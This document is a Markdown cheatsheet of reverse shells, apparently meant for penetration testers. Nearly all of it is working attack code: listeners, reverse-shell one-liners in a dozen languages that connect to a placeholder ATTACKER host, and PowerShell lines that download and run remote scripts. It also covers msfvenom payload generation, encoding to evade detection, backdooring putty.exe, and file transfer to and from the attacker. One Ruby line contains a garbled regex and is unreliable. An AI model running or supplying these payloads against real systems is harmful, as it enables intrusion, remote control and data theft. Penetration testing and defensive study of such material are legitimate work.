# Reverse Shell Cheatsheet

## Summary

A reverse shell is a connection initiated from the target back to the attacker, bypassing firewall rules that block inbound connections. The attacker starts a listener, then executes a payload on the target that connects back. This cheatsheet covers reverse shells in every major language, shell stabilization, encrypted shells, msfvenom payload generation, and file transfer methods.

## Listeners

### Netcat

```bash
# Basic listener
nc -lvnp 4444
ncat -lvnp 4444

# With output logging
nc -lvnp 4444 | tee shell.log
```

### Socat

```bash
# Basic listener
socat TCP-LISTEN:4444,reuseaddr -

# Full TTY listener (best quality shell)
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
```

### pwncat-cs

```bash
# Modern Python-based handler with auto-upgrade
pwncat-cs -lp 4444

# Within pwncat:
# Ctrl+D — drop to pwncat prompt
# upload/download — file transfer
# escalate — auto privesc
```

### Metasploit multi/handler

```bash
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST ATTACKER; set LPORT 4444; exploit"

# For staged payloads use windows/x64/meterpreter/reverse_tcp
# For stageless use windows/x64/meterpreter_reverse_tcp
```

### rlwrap (readline wrapper for dumb shells)

```bash
rlwrap nc -lvnp 4444
# Gives command history and line editing to basic shells
```

## Bash Reverse Shells

```bash
# Standard bash TCP
bash -i >& /dev/tcp/ATTACKER/4444 0>&1

# Bash alternative
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'

# Bash with exec
exec 5<>/dev/tcp/ATTACKER/4444; cat <&5 | while read line; do $line 2>&5 >&5; done

# Bash UDP
bash -i >& /dev/udp/ATTACKER/4444 0>&1

# Bash read-line
0<&196;exec 196<>/dev/tcp/ATTACKER/4444; sh <&196 >&196 2>&196

# Using /bin/sh instead of bash
/bin/sh -i >& /dev/tcp/ATTACKER/4444 0>&1

# Base64-encoded (bypass bad characters)
echo 'YmFzaCAtaSA+JiAvZGV2L3RjcC9BVFRBQ0tFUi80NDQ0IDA+JjE=' | base64 -d | bash
```

## Python Reverse Shells

```python
# Python 3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Python 2
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Python 3 with PTY (better shell)
python3 -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/bash")'

# Python for Windows
python -c "import socket,os,subprocess;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('ATTACKER',4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['cmd.exe'])"

# Short Python 3
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")'
```

## PHP Reverse Shells

```php
# PHP exec
php -r '$sock=fsockopen("ATTACKER",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# PHP proc_open
php -r '$sock=fsockopen("ATTACKER",4444);$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'

# PHP system
php -r '$sock=fsockopen("ATTACKER",4444);shell_exec("/bin/sh -i <&3 >&3 2>&3");'

# PHP with popen
php -r '$sock=fsockopen("ATTACKER",4444);popen("/bin/sh -i <&3 >&3 2>&3","r");'

# PHP web shell reverse connector
# Upload as .php file:
<?php
$sock = fsockopen("ATTACKER", 4444);
$descriptorspec = array(
   0 => $sock,
   1 => $sock,
   2 => $sock
);
$process = proc_open('/bin/sh', $descriptorspec, $pipes);
?>

# Pentestmonkey PHP reverse shell (most reliable for web upload)
# https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php
# Edit $ip and $port, upload, and trigger via browser
```

## Perl Reverse Shells

```perl
# Perl
perl -e 'use Socket;$i="ATTACKER";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# Perl without /bin/sh
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"ATTACKER:4444");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'

# Perl for Windows
perl -MIO -e '$c=new IO::Socket::INET(PeerAddr,"ATTACKER:4444");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby Reverse Shells

```ruby
# Ruby
ruby -rsocket -e 'f=TCPSocket.open("ATTACKER",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# Ruby without /bin/sh
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("ATTACKER","4444");loop{c.gets.chomp!;(exit! if $_=="exit");($_=~/444444/teleport/)?IO.popen($_,&->(io){c.print io.read}):IO.popen("#{$_} 2>&1","r"){|io|c.print io.read}}'

# Ruby for Windows
ruby -rsocket -e 'c=TCPSocket.new("ATTACKER","4444");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PowerShell Reverse Shells

```powershell
# PowerShell one-liner
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKER',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# PowerShell Base64 encoded (evade detection)
# Encode:
$Text = '$client = New-Object System.Net.Sockets.TCPClient("ATTACKER",4444);...'
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($Text)
$EncodedText = [Convert]::ToBase64String($Bytes)
# Execute:
powershell -e <base64_string>

# PowerShell via cmd
cmd /c powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"

# Powercat (PowerShell netcat)
IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/powercat.ps1');powercat -c ATTACKER -p 4444 -e cmd

# Nishang Invoke-PowerShellTcp
IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress ATTACKER -Port 4444

# ConPtyShell (full interactive PTY on Windows)
IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/Invoke-ConPtyShell.ps1');Invoke-ConPtyShell ATTACKER 4444
```

## Java Reverse Shells

```java
// Java runtime exec
Runtime r = Runtime.getRuntime();
Process p = r.exec("/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'");

// Command line
java -jar ysoserial.jar CommonsCollections1 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9BVFRBQ0tFUi80NDQ0IDA+JjE=}|{base64,-d}|{bash,-i}'
```

```bash
# Groovy (Jenkins Script Console)
String host="ATTACKER";int port=4444;String cmd="/bin/bash";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try{p.exitValue();break}catch(Exception e){}};p.destroy();s.close()
```

## Node.js Reverse Shells

```javascript
// Node.js
require('child_process').exec('bash -c "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"')

// Node.js alternative
(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var client=new net.Socket();client.connect(4444,"ATTACKER",function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});return /a/;})();

// Node.js for Windows
require('child_process').exec('powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient(\'ATTACKER\',4444);..."')
```

## Golang Reverse Shells

```bash
# Compile on attacker
# main.go:
# package main
# import (
#     "net"
#     "os/exec"
# )
# func main() {
#     c, _ := net.Dial("tcp", "ATTACKER:4444")
#     cmd := exec.Command("/bin/sh")
#     cmd.Stdin = c
#     cmd.Stdout = c
#     cmd.Stderr = c
#     cmd.Run()
# }

# Cross-compile
GOOS=linux GOARCH=amd64 go build -o shell main.go
GOOS=windows GOARCH=amd64 go build -o shell.exe main.go
```

## Netcat Reverse Shells

```bash
# Traditional netcat
nc -e /bin/sh ATTACKER 4444
nc -e cmd.exe ATTACKER 4444

# Netcat without -e (OpenBSD nc)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ATTACKER 4444 > /tmp/f

# Netcat alternative
nc ATTACKER 4444 | /bin/sh | nc ATTACKER 4445

# ncat (nmap's netcat) with SSL
ncat --ssl ATTACKER 4444 -e /bin/bash
```

## Socat Reverse Shells

```bash
# Basic socat reverse shell
socat TCP:ATTACKER:4444 EXEC:/bin/bash

# Full interactive TTY reverse shell (best quality)
# Listener:
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444
# Target:
socat TCP:ATTACKER:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane

# Socat encrypted reverse shell
# Generate cert: openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 30 -out shell.crt
# cat shell.key shell.crt > shell.pem
# Listener:
socat OPENSSL-LISTEN:4444,cert=shell.pem,verify=0 -
# Target:
socat OPENSSL:ATTACKER:4444,verify=0 EXEC:/bin/bash
```

## OpenSSL Encrypted Shells

```bash
# Generate certificate (attacker)
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes

# Listener (attacker)
openssl s_server -quiet -key key.pem -cert cert.pem -port 4444

# Reverse shell (target)
mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect ATTACKER:4444 > /tmp/s; rm /tmp/s
```

## Lua Reverse Shells

```bash
lua -e "require('socket');require('os');t=socket.tcp();t:connect('ATTACKER','4444');os.execute('/bin/sh -i <&3 >&3 2>&3');"

# Lua 5.1
lua5.1 -e 'local host, port = "ATTACKER", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, "r") local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## AWK Reverse Shell

```bash
awk 'BEGIN {s = "/inet/tcp/0/ATTACKER/4444"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Miscellaneous Shells

```bash
# xterm
xterm -display ATTACKER:1
# Attacker: Xnest :1 or xhost +target_ip

# telnet
rm -f /tmp/p; mknod /tmp/p p && telnet ATTACKER 4444 0</tmp/p | /bin/sh 1>/tmp/p

# C (compile on target or cross-compile)
gcc -o shell shell.c
# See msfvenom section for C payloads

# PHP with curl (web)
curl http://ATTACKER/shell.php | php

# War (Tomcat)
msfvenom -p java/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f war -o shell.war
# Deploy to /manager/html

# JSP
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f raw -o shell.jsp
```

## msfvenom Payloads

### Staged vs Stageless

| Type | Format | Description |
|------|--------|-------------|
| Staged | `windows/x64/meterpreter/reverse_tcp` | Small initial payload, downloads stage 2 from handler |
| Stageless | `windows/x64/meterpreter_reverse_tcp` | Complete payload in one, larger but more reliable |

### Common Payloads

```bash
# Windows
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o shell.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o meterpreter.exe

# Linux
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f elf -o shell.elf
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=ATTACKER LPORT=4444 -f elf -o meterpreter.elf

# PHP
msfvenom -p php/reverse_php LHOST=ATTACKER LPORT=4444 -f raw -o shell.php

# Python
msfvenom -p cmd/unix/reverse_python LHOST=ATTACKER LPORT=4444 -f raw

# ASP
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f asp -o shell.asp

# ASPX
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f aspx -o shell.aspx

# JSP
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f raw -o shell.jsp

# WAR
msfvenom -p java/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f war -o shell.war

# DLL
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f dll -o shell.dll

# MSI
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f msi -o shell.msi

# HTA
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f hta-psh -o shell.hta

# PowerShell
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER LPORT=4444 -f psh -o shell.ps1
msfvenom -p cmd/windows/powershell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f raw

# Shellcode (C)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f c
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f c

# Shellcode (Python)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f python
```

### Encoding / Evasion

```bash
# Encode with shikata_ga_nai
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER LPORT=4444 -e x64/xor_dynamic -i 5 -f exe -o encoded.exe

# List encoders
msfvenom --list encoders

# Inject into existing binary
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -x putty.exe -k -f exe -o backdoored_putty.exe
```

## Shell Stabilization

After catching a basic reverse shell, upgrade it to a full interactive TTY:

### Method 1: Python PTY (Most Common)

```bash
# On target
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Then Ctrl+Z to background

# On attacker
stty raw -echo; fg
# Then on target
export TERM=xterm
export SHELL=bash
stty rows 40 columns 160
```

### Method 2: script

```bash
# On target (if python not available)
script /dev/null -c bash
# Then Ctrl+Z to background
stty raw -echo; fg
export TERM=xterm
```

### Method 3: socat

```bash
# Transfer socat to target, then:
socat TCP:ATTACKER:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane

# Or use socat from target's existing tools
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER:4444
```

### Method 4: rlwrap

```bash
# On attacker (before catching shell)
rlwrap nc -lvnp 4444
# Provides readline support (arrow keys, history)
```

### Fix Terminal Size

```bash
# On attacker, check current terminal size
stty size
# Example: 50 200

# On target after stabilization
stty rows 50 columns 200
```

## File Transfer Methods

### Python HTTP Server

```bash
# Attacker: serve files
python3 -m http.server 8080

# Target: download
wget http://ATTACKER:8080/file -O /tmp/file
curl http://ATTACKER:8080/file -o /tmp/file
```

### Netcat File Transfer

```bash
# Receiver
nc -lvnp 4444 > file

# Sender
nc -w 3 ATTACKER 4444 < file
```

### PowerShell Download

```powershell
# Download file
Invoke-WebRequest -Uri http://ATTACKER:8080/file -OutFile C:\temp\file
(New-Object Net.WebClient).DownloadFile('http://ATTACKER:8080/file','C:\temp\file')
certutil -urlcache -split -f http://ATTACKER:8080/file C:\temp\file

# Upload file
Invoke-WebRequest -Uri http://ATTACKER:8080/upload -Method POST -InFile C:\temp\file
```

### Base64 Transfer (Small Files)

```bash
# Encode on source
base64 -w 0 file > file.b64
cat file.b64
# Copy the output

# Decode on target
echo 'BASE64_STRING' | base64 -d > file
```

### SCP / SSH

```bash
scp file user@target:/tmp/file
scp user@target:/tmp/file ./file
```

## References

- [PayloadsAllTheThings - Reverse Shell](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [RevShells Generator](https://www.revshells.com/)
- [PentestMonkey Reverse Shell Cheatsheet](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [Nishang](https://github.com/samratashok/nishang)
- [ConPtyShell](https://github.com/antonioCoco/ConPtyShell)
- [pwncat-cs](https://github.com/calebstewart/pwncat)
- [Powercat](https://github.com/besimorhino/powercat)
